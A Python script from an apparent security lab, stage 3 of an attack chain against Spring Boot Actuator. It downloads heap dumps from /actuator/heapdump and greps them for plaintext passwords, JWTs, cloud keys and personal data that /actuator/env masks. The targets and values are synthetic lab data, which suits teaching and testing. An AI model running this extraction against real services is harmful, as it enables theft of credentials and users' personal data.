#!/usr/bin/env python3
"""3단계 - 탈취.

/actuator/heapdump 로 JVM 힙 덤프를 내려받고, 평문 비밀번호·JWT 서명 키·세션 토큰·
클라우드 키·개인정보를 추출한다. /actuator/env 에서는 ****** 로 가려졌던 값이
힙 덤프에는 그대로 남아 있는지 비교한다.

힙 덤프 안의 문자열 표현(JDK 11 compact strings, 랩의 JDK 에서 실험으로 확인):
  - ASCII/Latin-1 문자열은 1바이트(Latin-1)로 저장된다 → 그냥 바이트 검색으로 보인다.
  - 한글 등 비 Latin 문자열은 UTF-16 으로 저장되는데 바이트 순서가 네이티브 순서다
    (x86 에서는 little-endian). 따라서 UTF-16LE 로 찾아야 한다. UTF-16BE 로는 안 보인다.

사용: python3 04_heapdump.py
"""
import base64
import hashlib
import os
import re
from collections import Counter

import labhttp as L

STAGE = "3-heapdump"
DUMP_DIR = os.path.join(L.EVIDENCE, "heapdump")
TARGETS = [
    ("gateway", "actuator/heapdump"),
    ("module-svc-member", "module-svc-member/actuator/heapdump"),
]

# (키, 표시명, 정규식) — ASCII 범위라 1바이트 저장분을 그대로 찾는다.
PATTERNS = [
    ("lab-secret", "비밀값(LAB-ONLY)", re.compile(rb"LAB-ONLY-[A-Za-z0-9/\-]{4,}")),
    ("lab-cloud-key", "클라우드 키(합성)", re.compile(rb"LABONLY[A-Za-z0-9/]{8,}")),
    ("jwt", "JWT 세션 토큰",
     re.compile(rb"eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{16,}")),
    ("db-endpoint", "내부 DB 주소",
     re.compile(rb"lab-mysql\.spring-actuator-lab\.svc\.cluster\.local:3306")),
    ("email", "이메일(합성)", re.compile(rb"[a-z]+@lab\.example")),
    ("phone", "휴대전화번호(합성)", re.compile(rb"010-0000-[0-9]{4}")),
]
NAMES = ["홍길동", "김영희", "이철수", "관리자"]
SENSITIVE_KEY = re.compile(r"password|secret|key|token|credential", re.I)


def jwt_payload(token):
    try:
        segment = token.split(".")[1]
        return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4)).decode("utf-8", "replace")
    except Exception:
        return "?"


def download(target, path):
    out = os.path.join(DUMP_DIR, f"{target}.hprof")
    L.log(f"--- {target}: GET /{path}")
    row, _ = L.request("GET", L.url(path), stage=STAGE, note=f"heapdump of {target}",
                       stream_to=out, timeout=300)
    if row["status"] != 200 or not os.path.exists(out):
        L.log(f"내려받기 실패: {row}")
        return None
    # 실제로 hprof 인지 확인한다 (매직: JAVA PROFILE 1.0.2)
    with open(out, "rb") as handle:
        magic = handle.read(18)
    L.log(f"내려받음: {row['resp_bytes']:,} B  {row['elapsed_ms']} ms  sha256={row['sha256']}  magic={magic!r}")
    return {"target": target, "path": "/" + path, "bytes": row["resp_bytes"], "sha256": row["sha256"],
            "elapsed_ms": row["elapsed_ms"], "magic": magic.decode("latin-1"), "file": out}


def scan(data):
    """ASCII 패턴과 한글 이름(UTF-16LE/BE)의 출현 횟수를 센다."""
    hits = {key: Counter() for key, _, _ in PATTERNS}
    for key, _, pattern in PATTERNS:
        for match in pattern.finditer(data):
            hits[key][match.group(0).decode("latin-1")] += 1
    names = {}
    for name in NAMES:
        names[name] = {"utf16le": data.count(name.encode("utf-16-le")),
                       "utf16be": data.count(name.encode("utf-16-be")),
                       "utf8": data.count(name.encode("utf-8"))}
    return hits, names


def masked_keys(target):
    _, body = L.request("GET", L.url(f"{target}/actuator/env"), stage=STAGE, note="env for comparison")
    env = L.as_json(body) or {}
    found = {}
    for source in env.get("propertySources", []):
        for name, prop in source.get("properties", {}).items():
            value = prop.get("value")
            if isinstance(value, str) and value == "******" and SENSITIVE_KEY.search(name):
                found[name] = source.get("name")
    return found


def render(result, hits, names, masked):
    lines = [f"## {result['target']} — `GET {result['path']}`", ""]
    lines.append(f"- 크기: {result['bytes']:,} B, 다운로드 {result['elapsed_ms']} ms, sha256 `{result['sha256']}`")
    lines.append(f"- /actuator/env 에서 `******` 로 가려진 민감 키: {len(masked)}개")
    for name, source in sorted(masked.items()):
        lines.append(f"    - `{name}` (출처: {source})")
    lines.append("")
    lines.append("| 분류 | 힙 덤프에서 | 값 (LAB 전용 합성값) | 발견 횟수 |")
    lines.append("|---|---|---|---|")
    for key, title, _ in PATTERNS:
        for value, count in hits[key].most_common(12):
            shown = value
            if key == "jwt":
                shown = value[:24] + "…  payload=" + jwt_payload(value)
            lines.append(f"| {title} | 평문 | `{shown}` | {count} |")
    for name, encodings in names.items():
        if encodings["utf16le"] or encodings["utf16be"]:
            lines.append(f"| 회원 이름(합성) | 평문 (UTF-16LE {encodings['utf16le']}, UTF-16BE {encodings['utf16be']}) "
                         f"| `{name}` | {encodings['utf16le'] + encodings['utf16be']} |")
    lines.append("")
    return lines


def main():
    L.log("=== 3단계 탈취: heapdump ===")
    os.makedirs(DUMP_DIR, exist_ok=True)
    report = ["# heapdump 추출 결과 (LAB 전용 합성 데이터)", ""]
    findings = {}

    for target, path in TARGETS:
        result = download(target, path)
        if result is None:
            continue
        with open(result["file"], "rb") as handle:
            data = handle.read()
        digest = hashlib.sha256(data).hexdigest()
        hits, names = scan(data)
        del data
        masked = {} if target == "gateway" else masked_keys("module-svc-member")
        report.extend(render(result, hits, names, masked))
        findings[target] = {
            "bytes": result["bytes"], "sha256": digest, "elapsed_ms": result["elapsed_ms"],
            "masked_keys": sorted(masked),
            "hits": {key: dict(values) for key, values in hits.items()},
            "names": names,
        }
        L.log(f"{result['target']}: 추출 결과")
        for key, title, _ in PATTERNS:
            for value, count in hits[key].most_common(5):
                shown = value[:24] + "…  payload=" + jwt_payload(value) if key == "jwt" else value
                print(f"  [{title}] {shown}  (×{count})")
        for name, encodings in names.items():
            if encodings["utf16le"] or encodings["utf16be"]:
                print(f"  [회원 이름(합성)] {name}  (UTF-16LE ×{encodings['utf16le']})")
        # 덤프 파일은 크므로 결과를 뽑은 뒤 지운다. 해시와 추출 결과만 남긴다.
        os.remove(result["file"])
        L.log(f"{result['target']}: sha256 재확인 {digest == result['sha256']}, 덤프 파일 삭제")

    L.save("heapdump-findings.md", "\n".join(report).encode())
    L.save("heapdump-findings.json", findings)
    L.log("저장: heapdump-findings.md, heapdump-findings.json")


if __name__ == "__main__":
    main()
